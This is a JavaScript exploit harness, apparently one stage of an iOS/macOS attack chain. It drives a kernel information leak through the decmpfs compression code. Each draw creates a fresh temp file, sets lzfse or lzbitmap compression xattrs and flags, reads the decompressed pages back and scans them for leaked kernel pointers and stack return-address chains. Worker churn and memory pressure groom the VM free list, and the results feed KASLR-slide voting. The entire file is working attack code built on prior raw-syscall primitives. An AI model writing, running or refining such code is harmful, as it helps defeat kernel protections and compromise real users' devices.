/* Fresh-file decmpfs draw harness (direct primitives, no Halfboard button).
 * Each sample creates a brand-new file via mkstempFile, sets xattr+flag,
 * preads once, analyzes, closes fd.  The decompressed 4 pages stay in the
 * new file's UBC cache instead of being freed back to the free-list head,
 * so successive samples walk the VM free list instead of self-recycling.
 * Optional initial writev pressure + worker churn, hold checks, disk guard.
 * fastFresh (default true) uses raw mkstempDprotected + calibrated fd to cut
 * B2 calls per draw from ~11 to 5; set fastFresh:false for the old path.
 * Tracks clean bandLos (byte4<0x80), per-draw drawLog, cleanKptrHist and
 * fill-artifact filtering for host voting via tools/kaslr_slide_host.py.
 * Config: window.__kasFreshCfg = {...}. State: window.__kasFresh.
 */
var W = window, s = W.sys, k = s && s.kaslr;
if (!k) return "no-kaslr";
if (W.__kasFresh && W.__kasFresh.running) return "already-running";
var cfg = W.__kasFreshCfg || {};
function num(v, d) { v = Number(v); return isFinite(v) ? v : d; }
function normMode(v) {
  if (v == null || v === "") return "lzfse";
  var s = String(v).trim().toLowerCase().replace(/[-_]/g, "");
  if (s === "lzfse") return "lzfse";
  if (s === "lzbitmap") return "lzbitmap";
  return null;
}
var xattrMode = normMode(cfg.xattrMode != null ? cfg.xattrMode : cfg.bug);
if (!xattrMode) return "bad-xattr-mode";
var C = {
  maxSamples: num(cfg.maxSamples, 200),
  xattrMode: xattrMode,
  paceMs: num(cfg.paceMs, 100),
  pressureCalls: num(cfg.pressureCalls, 0),
  pressureBufMB: num(cfg.pressureBufMB, 8),
  callsPerPressureFile: num(cfg.callsPerPressureFile, 2),
  workers: num(cfg.workers, 0),
  workerIdleMs: num(cfg.workerIdleMs, 1500),
  midChurnEvery: num(cfg.midChurnEvery, 0),
  midChurnCount: num(cfg.midChurnCount != null ? cfg.midChurnCount : 60, 60),
  midChurnWaitMs: num(cfg.midChurnWaitMs, 2000),
  midChurnIdleMs: num(cfg.midChurnIdleMs, 1500),
  waitAfterChurnMs: num(cfg.waitAfterChurnMs, 6000),
  keepPressure: cfg.keepPressure === true,
  bfreeFloorGiB: num(cfg.bfreeFloorGiB, 8),
  stopOnChain: cfg.stopOnChain !== false,
  captureHex: cfg.captureHex !== false,
  prefix: cfg.prefix || "nckf",
  holdMB: num(cfg.holdMB, 0),
  sustainMs: num(cfg.sustainMs, 100),
  holdFill: cfg.holdFill || "sparse",
  releaseHoldAtFinish: cfg.releaseHoldAtFinish !== false,
  captureMax: num(cfg.captureMax, 4),
  captureKptr: num(cfg.captureKptr, 8),
  cleanKptrAlert: num(cfg.cleanKptrAlert, 4),
  fastFresh: cfg.fastFresh !== false
};
function holdState() {
  var st = null; try { st = s.status(); } catch (e) {}
  return { w18status: W.w18status, w18ready: W.w18ready,
    pg: W.__pg ? W.__pg.g : null, S: st ? String(st.S) : null };
}
function holdWhy(base) {
  var h = holdState();
  if (String(h.w18status) !== String(base.w18status)) return "w18status " + base.w18status + "->" + h.w18status;
  if (String(h.pg) !== String(base.pg)) return "pg " + base.pg + "->" + h.pg;
  if (String(h.S) !== String(base.S)) return "S " + base.S + "->" + h.S;
  return null;
}
var base = holdState();
var expectedS = cfg.expectedS != null ? String(cfg.expectedS) : null;
if (base.w18status !== "ready" || base.pg !== 1 ||
    !/^0x[0-9a-f]+$/.test(String(base.S)) ||
    (expectedS !== null && expectedS !== "" && String(base.S) !== expectedS))
  return "baseline-bad " + JSON.stringify(base);
var T = W.__kasFresh = {
  running: true, done: false, stop: null, err: null, abort: null, phase: "start",
  xattrMode: C.xattrMode,
  t0: Date.now(), log: [], samples: 0, ok: 0, fail: 0, foreign: 0,
  kptrMax: 0, kptrSum: 0, chainPages: 0, chainBest: 0, framePairs: 0,
  stackPages: 0, distinctFirst32: {}, distinctCount: 0, dupDraws: 0,
  words: [], wordSeen: {}, chainDetails: [], hits: [], kptrHist: [],
  nonzeroHist: [], first32s: [], pressureCalls: 0, pressureBytes: 0,
  pressFds: [], pressClosed: false, workers: 0, spawnFail: 0, liveWorkers: [],
  snapHex: null, snapMeta: null, snaps: [], holdCheck: null, bfree: null,
  holdMB: 0, sustainTicks: 0, holdErr: null,
  cleanKptrMax: 0, cleanKptrSum: 0, topHits: [],
  bandLos: [], bandLosSeen: {}, bandLosFed: 0, cleanLos: [],
  cleanKptrHist: [], drawLog: [], cleanSampleCount: 0,
  sampleFd: null, fastDraws: 0, fastCalibrations: 0, fastFallbacks: 0
};
var holdTimer = null;
function log(x) { T.log.push(new Date().toISOString().slice(11, 19) + " " + x); if (T.log.length > 400) T.log.shift(); }
function sleep(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
function pushWord(lo) {
  if (!lo) return false;
  var v = lo >>> 0; if (!v || T.wordSeen[v] || T.words.length >= 2048) return false;
  T.wordSeen[v] = 1; T.words.push(v); return true;
}
function isFeBand(v, o) {
  return v[o + 5] === 0xfe && v[o + 6] === 0xff && v[o + 7] === 0xff &&
    v[o + 4] < 0x80 &&
    !(v[o] === 0xff && v[o + 1] === 0xff && v[o + 2] === 0xff && v[o + 3] === 0xff && v[o + 4] === 0xff);
}
/* Count band words that look like real kernel pointers: byte4 < 0x80
 * (the repeating 0xfffffe... fill artifact has byte4=0xfd/0xfe/0xff). */
function cleanBandCount(v) {
  var n = 0;
  if (!v || v.length < 65536) return 0;
  for (var p = 0; p < 4; p++) {
    var base = p * 16384;
    for (var o = 0; o + 8 <= 16384; o += 8) {
      var off = base + o;
      if (v[off + 5] === 0xfe && v[off + 6] === 0xff && v[off + 7] === 0xff &&
          v[off + 4] < 0x80) n++;
    }
  }
  return n;
}
function cleanBandLos(v) {
  var out = [];
  if (!v || v.length < 65536) return out;
  for (var p = 0; p < 4; p++) {
    var base = p * 16384;
    for (var o = 0; o + 8 <= 16384; o += 8) {
      var off = base + o;
      if (v[off + 5] === 0xfe && v[off + 6] === 0xff && v[off + 7] === 0xff &&
          v[off + 4] < 0x80) {
        var lo = (v[off] | (v[off + 1] << 8) | (v[off + 2] << 16) | (v[off + 3] << 24)) >>> 0;
        if (lo) out.push(lo);
      }
    }
  }
  return out;
}
function pushBandLo(lo) {
  if (!lo) return false;
  var v = lo >>> 0; if (!v) return false;
  pushWord(v);
  if (T.bandLosSeen[v] || T.bandLos.length >= 2048) return false;
  T.bandLosSeen[v] = 1; T.bandLos.push(v); T.bandLosFed++; return true;
}
function harvest(v) {
  var out = { pairs: 0, added: 0 };
  if (!v || v.length < 65536) return out;
  for (var p = 0; p < 4; p++) {
    var pb = p * 16384;
    for (var o = 0; o + 16 <= 16384; o += 16) {
      var off = pb + o;
      if (!isFeBand(v, off)) continue;
      var tgt = v[off] | ((v[off + 1] & 0x3f) << 8);
      if ((tgt & 15) || tgt <= o || tgt + 8 >= 16384) continue;
      var x30 = off + 8;
      if (v[x30 + 4] !== 0x00) continue;
      var lo = (v[x30] | (v[x30 + 1] << 8) | (v[x30 + 2] << 16) | (v[x30 + 3] << 24)) >>> 0;
      if (!lo) continue;
      out.pairs++;
      if (pushWord(lo)) out.added++;
    }
  }
  if (out.pairs) { T.framePairs += out.pairs; T.stackPages++; }
  return out;
}
function collectChain(r) {
  var st = r && r.stats; if (!st) return;
  var det = st.chainDetails || [];
  for (var i = 0; i < det.length; i++) {
    if (T.chainDetails.length < 16) T.chainDetails.push(det[i]);
    var lk = det[i].links || [];
    for (var j = 0; j < lk.length; j++) {
      var raw = lk[j].retLo != null ? lk[j].retLo : lk[j].ret;
      if (raw == null) continue;
      var lo = typeof raw === "string" ? parseInt(raw.replace(/^0x/i, ""), 16) >>> 0 : (raw >>> 0);
      pushWord(lo);
    }
  }
}
function hexView(v) { var o = ""; for (var i = 0; i < v.length; i++) { var b = v[i]; o += (b < 16 ? "0" : "") + b.toString(16); } return o; }
function allocHold(mb) {
  if (mb <= 0) return 0;
  try {
    var chunks = [], CH = 16, got = 0, x = 0x9e3779b9;
    while (got < mb) {
      var n = Math.min(CH, mb - got);
      var u = new W.Uint32Array(n * 1024 * 1024 / 4);
      if (C.holdFill === "sparse") {
        for (var i = 0; i < u.length; i += 4096) { x ^= x << 13; x ^= x >>> 17; x ^= x << 5; u[i] = x; }
      } else {
        for (var j = 0; j < u.length; j++) { x ^= x << 13; x ^= x >>> 17; x ^= x << 5; u[j] = x; }
      }
      chunks.push(u); got += n;
    }
    T.holdChunks = chunks; W.__kasFreshHold = chunks; T.holdMB = got;
    if (C.sustainMs > 0) {
      holdTimer = setInterval(function () {
        try {
          var ch = T.holdChunks; if (!ch) return;
          for (var c = 0; c < ch.length; c++) {
            var u2 = ch[c];
            for (var k = 0; k < u2.length; k += 4096) u2[k] = (u2[k] + 0x9e3779b9) | 0;
          }
          T.sustainTicks++;
        } catch (e) {}
      }, C.sustainMs);
    }
    return got;
  } catch (e) { T.holdErr = String(e && e.message || e); return -1; }
}
function releaseHold() {
  if (holdTimer) { try { clearInterval(holdTimer); } catch (e) {} holdTimer = null; }
  if (C.releaseHoldAtFinish) {
    T.holdChunks = null;
    try { W.__kasFreshHold = null; } catch (e) {}
    T.holdMB = 0;
  }
}
function bfree() {
  try { var d = k.containerPath().root + "/tmp"; var st = s.statfs(d); return st ? { bfree: Number(st.bfree), bsize: Number(st.bsize) || 4096 } : null; }
  catch (e) { return null; }
}
function makeBuf(mb, seed) {
  var n = Math.max(16, Math.round(mb * 1024 * 1024));
  var ab = new W.ArrayBuffer(n), u32 = new W.Uint32Array(ab), x = seed >>> 0 || 0x5bf03635;
  for (var i = 0; i < u32.length; i++) { x ^= x << 13; x ^= x >>> 17; x ^= x << 5; u32[i] = x || 0x13572468; }
  var dp = k.dataPtr(ab); if (!dp || !dp.data) return null;
  var iov = new Uint8Array(16), dv = new DataView(iov.buffer);
  dv.setBigUint64(0, dp.data, true); dv.setBigUint64(8, BigInt(n), true);
  return { ab: ab, iov: iov, bytes: n };
}
function writeOnce(sess, buf) {
  return s.b2.call("writev", { x0: BigInt(sess.fd), x1: "h+0x1500", x2: 1n },
    { prepare: function (ctx) { return ctx.writeBytes(0x1500, buf.iov); } });
}
function cstr(s) {
  s = String(s);
  var out = new Uint8Array(s.length + 1);
  for (var i = 0; i < s.length; i++) out[i] = s.charCodeAt(i) & 0xff;
  return out;
}
function rawMkstemp(template) {
  var b = cstr(template);
  return s.b2.call("mkstempDprotected", { x0: "h+0x1000", x1: 1n, x2: 0n },
    { prepare: function (c) { return c.writeBytes(0x1000, b); } });
}
function calibrateSampleFd() {
  var cr = k.containerPath();
  if (!cr || !cr.ok) return null;
  var tmpl = cr.root + "/tmp/" + (C.prefix || "nckf") + "XXXXXX";
  var before = {};
  for (var fd = 3; fd <= 32; fd++) {
    var f0 = k.fstat(fd);
    if (f0 && f0.ok) before[fd] = f0.inoHex || "1";
  }
  var mr = rawMkstemp(tmpl);
  if (!mr || !mr.ok) return null;
  var found = null;
  for (var fd2 = 3; fd2 <= 32; fd2++) {
    var f1 = k.fstat(fd2);
    if (f1 && f1.ok && (!before[fd2] || before[fd2] !== (f1.inoHex || "1"))) {
      if (f1.mode === 33152 || f1.size === 0) { found = fd2; break; }
    }
  }
  if (found != null) { try { k.closeFd(found); } catch (e) {} }
  T.fastCalibrations++;
  return found;
}
function fastSample() {
  var r = { ok: false };
  if (T.sampleFd == null) {
    T.sampleFd = calibrateSampleFd();
    if (T.sampleFd == null) return r;
    log("fast sample fd=" + T.sampleFd);
  }
  var cr = k.containerPath();
  if (!cr || !cr.ok) { r.e = "container"; return r; }
  var tmpl = cr.root + "/tmp/" + (C.prefix || "nckf") + "XXXXXX";
  var fd = T.sampleFd, created = false;
  try {
    var mr = rawMkstemp(tmpl);
    if (!mr || !mr.ok) { r.e = "mkstemp"; return r; }
    created = true;
    var sx = k.setXattr(fd, { mode: C.xattrMode });
    if (!sx.ok) { r.e = "xattr:" + sx.e; return r; }
    var sc = k.setCompressed(fd, {});
    if (!sc.ok) { r.e = "flag:" + sc.e; return r; }
    var rd = k.readOnce(fd, {});
    if (!rd.ok) { r.e = "pread:" + rd.e; return r; }
    r.ok = true; r.stats = k.analyze(rd.view, { mode: C.xattrMode });
    r.mode = C.xattrMode; r.view = rd.view;
    return r;
  } catch (e) {
    r.e = "throw:" + String(e && e.message || e);
    return r;
  } finally {
    if (created) { try { k.closeFd(fd); } catch (eC) {} }
  }
}
function closeAll() {
  releaseHold();
  for (var i = 0; i < T.liveWorkers.length; i++) { try { T.liveWorkers[i].terminate(); } catch (e) {} }
  T.liveWorkers = [];
  for (var j = 0; j < T.pressFds.length; j++) {
    var ps = T.pressFds[j];
    try {
      if (!C.keepPressure) { try { k.truncatePath(ps.path, 1); } catch (e2) {} }
      ps.close();
    } catch (e3) {}
  }
  T.pressFds = [];
  T.pressClosed = true;
}
function finish(reason) {
  if (T.done) return;
  T.done = true; T.running = false; T.stop = reason; T.elapsedMs = Date.now() - T.t0;
  try { closeAll(); } catch (e) {}
  T.holdCheck = holdState();
  T.bfree = bfree();
  log("FINISH " + reason + " mode=" + T.xattrMode +
    " samples=" + T.samples + " ok=" + T.ok + " fail=" + T.fail +
    " kptrMax=" + T.kptrMax + " cleanMax=" + T.cleanKptrMax + " chainPages=" + T.chainPages + " chainBest=" + T.chainBest +
    " framePairs=" + T.framePairs + " stackPages=" + T.stackPages + " words=" + T.words.length +
    " bandLos=" + T.bandLos.length + " cleanSum=" + T.cleanKptrSum + " cleanSamples=" + T.cleanSampleCount +
    " fast=" + T.fastDraws + " cal=" + T.fastCalibrations + " fb=" + T.fastFallbacks +
    " distinct=" + T.distinctCount + " dup=" + T.dupDraws + " hold=" + JSON.stringify(T.holdCheck));
}
async function churn(count, idleMs) {
  var src = "self.onmessage=function(e){ if(e.data==='ping') self.postMessage('pong'); };";
  src = "self.onmessage=function(e){ if(e.data==='ping') self.postMessage('pong'); };";
  var url = W.URL.createObjectURL(new W.Blob([src], { type: "text/javascript" }));
  var ws = [];
  for (var i = 0; i < count; i++) {
    try { var w = new W.Worker(url); w.postMessage("ping"); ws.push(w); T.liveWorkers.push(w); }
    catch (e) { T.spawnFail++; break; }
  }
  await sleep(idleMs);
  for (var j = 0; j < ws.length; j++) { try { ws[j].terminate(); } catch (e) {} }
  var ix = T.liveWorkers.length;
  T.liveWorkers = [];
  try { W.URL.revokeObjectURL(url); } catch (e2) {}
  T.workers += ws.length;
  return ws.length;
}
async function prime() {
  if (C.pressureCalls <= 0) return true;
  T.phase = "prime";
  var buf = makeBuf(C.pressureBufMB, 0x5bf03635);
  if (!buf) { finish("dataprt-fail"); return false; }
  var sess = null, inFile = 0;
  for (var c = 0; c < C.pressureCalls; c++) {
    var hw = holdWhy(base); if (hw) { T.abort = hw; finish("hold-during-prime"); return false; }
    var bf = bfree();
    if (bf && bf.bfree * bf.bsize < C.bfreeFloorGiB * 1073741824) { log("DISK-GUARD"); break; }
    if (!sess || inFile >= C.callsPerPressureFile) {
      sess = k.openSession({ prefix: "ncpress" });
      if (!sess || !sess.ok) { finish("press-open-fail"); return false; }
      T.pressFds.push(sess); inFile = 0;
    }
    var before = k.fstat(sess.fd);
    var bsz = (before && before.ok) ? Number(before.size) : 0;
    var rr = writeOnce(sess, buf);
    if (!rr || !rr.ok) { finish("writev-fail:" + JSON.stringify(rr && rr.e || rr)); return false; }
    var aft = k.fstat(sess.fd);
    if (aft && aft.ok) { var d = Number(aft.size) - bsz; if (d > 0) T.pressureBytes += d; }
    T.pressureCalls++; inFile++;
    await sleep(0);
  }
  log("prime calls=" + T.pressureCalls + " bytes=" + T.pressureBytes + " (~" + (T.pressureBytes / 1073741824).toFixed(2) + " GiB)");
  return true;
}
async function run() {
  try {
    await sleep(0);
    log("baseline ok " + JSON.stringify(base) + " cfg=" + JSON.stringify(C));
    if (!(await prime())) return;
    if (C.holdMB > 0) {
      T.phase = "hold";
      var gotH = allocHold(C.holdMB);
      log("hold allocated=" + gotH + " MB sustain=" + C.sustainMs + "ms err=" + T.holdErr);
      await sleep(500);
    }
    if (C.workers > 0) {
      T.phase = "churn";
      var nw = await churn(C.workers, C.workerIdleMs);
      log("workers spawned+terminated=" + nw + " spawnFail=" + T.spawnFail + " wait=" + C.waitAfterChurnMs + "ms");
      await sleep(C.waitAfterChurnMs);
    }
    T.phase = "sample";
    for (var i = 1; i <= C.maxSamples; i++) {
      var hw = holdWhy(base); if (hw) { T.abort = hw; finish("hold-sample-" + i); return; }
      if (C.midChurnEvery > 0 && i > 1 && (i - 1) % C.midChurnEvery === 0) {
        log("mid churn " + C.midChurnCount + " at sample " + i);
        await churn(C.midChurnCount, C.midChurnIdleMs);
        await sleep(C.midChurnWaitMs);
        hw = holdWhy(base); if (hw) { T.abort = hw; finish("hold-midchurn-" + i); return; }
      }
      var r = { ok: false };
      if (C.fastFresh) {
        r = fastSample();
        if (r.ok) T.fastDraws++;
        else if (T.sampleFd != null) {
          var oldFd = T.sampleFd;
          T.sampleFd = calibrateSampleFd();
          if (T.sampleFd != null) { T.fastFallbacks++; r = fastSample(); }
        }
      } else {
        var mk = k.mkstempFile({ prefix: C.prefix || C.prefix });
        if (!mk || !mk.ok) { T.fail++; T.failE = "mkstemp:" + ((mk && mk.e) || ""); if (T.fail >= 5) { finish("too-many-fails"); return; } await sleep(C.paceMs); continue; }
        try {
          var sx = k.setXattr(mk.fd, { mode: C.xattrMode });
          if (!sx.ok) { r.e = "xattr:" + sx.e; }
          else {
            var sc = k.setCompressed(mk.fd, {});
            if (!sc.ok) { r.e = "flag:" + sc.e; }
            else {
              var rd = k.readOnce(mk.fd, {});
              if (!rd.ok) { r.e = "pread:" + rd.e; }
              else { r.ok = true; r.stats = k.analyze(rd.view, { mode: C.xattrMode }); r.view = rd.view; }
            }
          }
        } catch (e) { r.e = "throw:" + String(e && e.message || e); }
        try { k.closeFds(mk.fds); } catch (eC) {}
      }
      T.samples++;
      if (r.ok && r.stats) {
        T.ok++;
        var st = r.stats;
        T.foreign += st.foreign || 0;
        T.kptrSum += st.kptrCount || 0;
        if ((st.kptrCount || 0) > T.kptrMax) T.kptrMax = st.kptrCount || 0;
        var ck = cleanBandCount(r.view);
        T.cleanKptrSum += ck;
        if (ck > T.cleanKptrMax) T.cleanKptrMax = ck;
        if (ck > 0) {
          T.cleanSampleCount++;
          var clos = cleanBandLos(r.view);
          if (T.cleanLos.length < 64) T.cleanLos.push(clos.slice(0, 8).map(function (x) { return "0x" + x.toString(16); }));
          if (T.cleanKptrHist.length < 120)
            T.cleanKptrHist.push({ s: i, ck: ck, k: st.kptrCount || 0, f: st.foreign || 0, nz: st.nonzero || 0, los: clos.slice(0, 4).map(function (x) { return "0x" + x.toString(16); }) });
          for (var bi = 0; bi < clos.length; bi++) pushBandLo(clos[bi]);
        }
        if (Array.isArray(st.bandLos)) {
          for (var sb = 0; sb < st.bandLos.length; sb++) {
            var sbv = st.bandLos[sb];
            var sbn = typeof sbv === "string" ? parseInt(sbv.replace(/^0x/i, ""), 16) : sbv;
            if (isFinite(sbn)) pushBandLo(sbn >>> 0);
          }
        }
        if ((st.nonzero || 0) > 0 && T.nonzeroHist.length < 120) T.nonzeroHist.push(st.nonzero);
        var f32 = String(st.first32 || "");
        T.drawLog.push({ s: i, k: st.kptrCount || 0, ck: ck, nz: st.nonzero || 0, f: st.foreign || 0, cp: st.chainPages || 0, cb: st.chainBest || 0, f32: f32 });
        if (f32 && !T.distinctFirst32[f32]) { T.distinctFirst32[f32] = 1; T.distinctCount++; }
        else T.dupDraws++;
        if (T.first32s.length < 20) T.first32s.push(f32);
        if ((st.kptrCount || 0) >= 1 && T.kptrHist.length < 120)
          T.kptrHist.push({ s: i, k: st.kptrCount || 0, ck: ck, f: st.foreign || 0, nz: st.nonzero || 0, cp: st.chainPages || 0, cb: st.chainBest || 0 });
        if ((st.kptrCount || 0) > 0 || ck > 0) {
          T.topHits.push({ s: i, k: st.kptrCount || 0, ck: ck, nz: st.nonzero || 0, f: st.foreign || 0, cp: st.chainPages || 0, cb: st.chainBest || 0, f32: f32 });
          if (T.topHits.length > 24) T.topHits.shift();
        }
        if (ck >= C.cleanKptrAlert || ck > 0 && (st.kptrCount || 0) >= 8)
          log("CLEANKPTR sample " + i + " ck=" + ck + " kptr=" + st.kptrCount + " nz=" + st.nonzero);
        if (st.chainPages) {
          T.chainPages += st.chainPages;
          if (st.chainBest > T.chainBest) T.chainBest = st.chainBest;
          T.hits.push({ s: i, kptr: st.kptrCount || 0, clean: ck, chainPages: st.chainPages, chainBest: st.chainBest, foreign: st.foreign || 0 });
          log("CHAIN sample " + i + " chainPages=" + st.chainPages + " chainBest=" + st.chainBest + " kptr=" + st.kptrCount + " ck=" + ck);
        }
        collectChain(r);
        var hp = harvest(r.view);
        if (hp.pairs) log("FRAMEPAIRS sample " + i + " pairs=" + hp.pairs + " added=" + hp.added + " kptr=" + st.kptrCount);
        if (C.captureHex && T.snaps.length < C.captureMax &&
            ((st.kptrCount || 0) >= C.captureKptr || st.chainPages || ck >= C.cleanKptrAlert)) {
          var hxv = hexView(r.view);
          var sm = { s: i, kptr: st.kptrCount || 0, clean: ck, chainPages: st.chainPages || 0,
            chainBest: st.chainBest || 0, foreign: st.foreign || 0, first32: st.first32,
            chainDetails: st.chainDetails || [] };
          T.snaps.push({ meta: sm, hex: hxv });
          if (!T.snapHex) { T.snapHex = hxv; T.snapMeta = sm; }
          log("CAPTURED hex sample " + i + " idx=" + (T.snaps.length - 1) + " ck=" + ck + " kptr=" + st.kptrCount);
        }
        if (i === 1 || i % 10 === 0 || hp.pairs || st.chainPages || ck > 0)
          log("sample " + i + "/" + C.maxSamples + " ok=" + T.ok + " fail=" + T.fail +
            " foreign=" + T.foreign + " kptrMax=" + T.kptrMax + " cleanMax=" + T.cleanKptrMax +
            " cleanSum=" + T.cleanKptrSum + " bandLos=" + T.bandLos.length + " nz=" + st.nonzero +
            " distinct=" + T.distinctCount + " dup=" + T.dupDraws +
            " chainPages=" + T.chainPages + " framePairs=" + T.framePairs);
        if (C.stopOnChain && T.chainPages > 0 && T.chainBest >= 3) { finish("chain-found s=" + i + " best=" + T.chainBest); return; }
      } else {
        T.fail++; T.failE = r.e || "fail";
        log("sample-fail " + i + " " + T.failE);
        if (T.fail >= 5) { finish("too-many-fails"); return; }
      }
      await sleep(C.paceMs);
    }
    finish("max-samples");
  } catch (e) {
    T.err = String(e && (e.stack || e.message) || e);
    log("ERR " + T.err); finish("throw");
  }
}
T.stopNow = function (reason) { try { finish(reason || "manual-stop"); } catch (e) {} return T.stop; };
run();
return "started fresh cfg=" + JSON.stringify(C);
